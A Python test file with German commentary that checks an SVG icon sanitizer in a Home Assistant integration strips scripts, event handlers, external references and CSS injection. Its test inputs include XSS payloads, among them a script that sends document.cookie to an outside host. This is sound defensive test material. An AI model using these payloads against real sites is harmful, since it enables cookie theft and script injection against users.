"""Was der Hub ausliefert, darf ein Renderer blind einsetzen.

Diese Zusage ist neu, und sie ist eine Antwort auf eine Frage, die ein
fremder Renderer-Entwickler gestellt hat: "Darf ich das Symbol eines
Providers einfach ins DOM setzen?" Solange die Antwort "vermutlich schon"
lautete, musste sie jeder Renderer selbst beantworten -- in JavaScript,
in Rust, in Kotlin, jeder mit eigenen Luecken.

Der Angreifer ist hier nicht der Provider. Der laeuft als Integration in
Home Assistant und haette ohnehin alles. Es ist das, was ein gutartiger
Provider unbeabsichtigt weiterreicht: ein Geraetename aus dem Netz, ein
Feld aus einer Cloud-Antwort, ein Herstellerstring aus einem Mesh, der in
einen Symbolsatz wandert.
"""

from __future__ import annotations

from custom_components.spatial_hub.svg import clean_icon_set, clean_svg

GOOD = '<svg viewBox="0 0 24 24"><path d="M4 4h16v16H4z" fill="#4caf50"/></svg>'


def test_an_ordinary_icon_comes_through_unharmed():
    """Die Haelfte, die dem Provider gehoert, bleibt seine.

    Ein Sieb, das auch das Gute zerreibt, wird abgeschaltet -- und dann
    ist niemandem geholfen.
    """
    cleaned = clean_svg(GOOD)
    assert "<svg" in cleaned
    assert 'd="M4 4h16v16H4z"' in cleaned
    assert 'fill="#4caf50"' in cleaned
    assert 'viewBox="0 0 24 24"' in cleaned.replace("viewbox", "viewBox")


def test_a_script_never_survives():
    markup = '<svg><script>fetch("https://elsewhere/" + document.cookie)</script>'\
             '<path d="M0 0h1v1H0z"/></svg>'
    cleaned = clean_svg(markup)
    assert "script" not in cleaned.lower()
    assert "fetch" not in cleaned
    # Und das Symbol bleibt trotzdem ein Symbol.
    assert 'd="M0 0h1v1H0z"' in cleaned


def test_an_event_handler_never_survives():
    """`onload` ist der Weg, der keinen eigenen Tag braucht."""
    for attribute in ("onload", "onclick", "onmouseover", "onerror"):
        cleaned = clean_svg(f'<svg {attribute}="alert(1)"><path d="M0 0"/></svg>')
        assert attribute not in cleaned.lower()
        assert "alert" not in cleaned


def test_nothing_is_fetched_from_outside():
    """Ein Abruf nach draussen verraet schon durch sein Stattfinden, dass
    dieses Haus dieses Panel gerade offen hat."""
    outside = [
        '<svg><image href="https://elsewhere/pixel.png"/><path d="M0 0"/></svg>',
        '<svg><use href="https://elsewhere/evil.svg#x"/><path d="M0 0"/></svg>',
        '<svg><path d="M0 0" fill="url(https://elsewhere/p.svg#g)"/></svg>',
        '<svg><foreignObject><iframe src="https://elsewhere"></iframe>'
        '</foreignObject><path d="M0 0"/></svg>',
    ]
    for markup in outside:
        cleaned = clean_svg(markup)
        assert "elsewhere" not in cleaned, markup
        assert "iframe" not in cleaned.lower()


def test_a_local_reference_is_still_allowed():
    """Ein Verlauf ist ein Verweis in dieselbe Zeichnung, kein Aufruf.

    Er faellt nicht mit heraus, sonst waere jedes Symbol mit einem
    Farbverlauf schwarz -- und die Regel, die alles Gute mitnimmt, wird
    zur Regel, die niemand einschaltet.
    """
    markup = (
        '<svg><defs><linearGradient id="g"><stop offset="0" stop-color="#fff"/>'
        '</linearGradient></defs><path d="M0 0" fill="url(#g)"/></svg>'
    )
    cleaned = clean_svg(markup)
    assert 'fill="url(#g)"' in cleaned
    assert "linearGradient" in cleaned or "lineargradient" in cleaned


def test_a_javascript_url_is_not_a_colour():
    for value in ("javascript:alert(1)", "data:text/html,<script>x</script>"):
        cleaned = clean_svg(f'<svg><path d="M0 0" fill="{value}"/></svg>')
        assert "javascript" not in cleaned.lower()
        assert "script" not in cleaned.lower()


def test_a_style_attribute_does_not_get_a_second_door():
    """`style` traegt `url(...)` noch einmal, nur in einer anderen
    Sprache -- und die will hier niemand parsen."""
    cleaned = clean_svg(
        '<svg><path d="M0 0" style="background:url(https://elsewhere)"/></svg>'
    )
    assert "style" not in cleaned.lower()
    assert "elsewhere" not in cleaned


def test_what_is_not_an_icon_becomes_nothing():
    """Nichts ist eine gueltige Antwort: der Aufrufer faellt dann auf das
    MDI-Icon zurueck, das der Node ohnehin nennt."""
    assert clean_svg(None) == ""
    assert clean_svg("") == ""
    assert clean_svg("   ") == ""
    assert clean_svg("<p>kein Symbol</p>") == ""
    assert clean_svg({"svg": GOOD}) == ""
    # Und ein halbes Megabyte ist kein Symbol, sondern eine Leitung.
    assert clean_svg("<svg>" + "<path d='M0 0'/>" * 5000 + "</svg>") == ""


def test_a_whole_icon_set_goes_through_the_same_sieve():
    found = clean_icon_set({
        "mdi:lan-connect": {"svg": GOOD, "default_color": "#4caf50"},
        "mdi:evil": {"svg": '<svg onload="alert(1)"><path d="M0 0"/></svg>'},
        "mdi:nothing": {"svg": "<p>nope</p>"},
        "mdi:wrong-shape": "not a dict",
    })
    assert set(found) == {"mdi:lan-connect", "mdi:evil"}
    assert found["mdi:lan-connect"]["default_color"] == "#4caf50"
    assert "onload" not in found["mdi:evil"]["svg"].lower()
    # Was gar nichts uebrig laesst, taucht nicht als leerer Eintrag auf.
    assert "mdi:nothing" not in found


def test_a_colour_cannot_open_a_bracket():
    """Sie landet in einem Stylesheet, also darf sie dort nichts oeffnen."""
    found = clean_icon_set({
        "a": {"svg": GOOD, "default_color": "red; background:url(https://elsewhere)"},
        "b": {"svg": GOOD, "default_color": "#4caf50"},
    })
    assert "default_color" not in found["a"], "eine Farbe mit Semikolon ist keine"
    assert found["b"]["default_color"] == "#4caf50"


def test_the_promise_holds_at_the_registry_door():
    """Nicht die Funktion allein zaehlt, sondern dass sie im Weg steht.

    Ein Sieb, an dem die Daten vorbeilaufen, ist kein Sieb.
    """
    from custom_components.spatial_hub.registry import Provider

    provider = Provider.from_registration(
        {
            "provider_id": "acme",
            "name": "Acme",
            "api_version": 1,
            "data": lambda: {},
            "icon_set": {
                "mdi:router": {
                    "svg": '<svg onload="alert(1)"><script>x</script>'
                           '<path d="M0 0h1v1H0z"/></svg>',
                },
            },
        }
    )
    svg = provider.icon_set["mdi:router"]["svg"]
    assert "onload" not in svg.lower()
    assert "script" not in svg.lower()
    assert 'd="M0 0h1v1H0z"' in svg, "und das Symbol ist noch da"
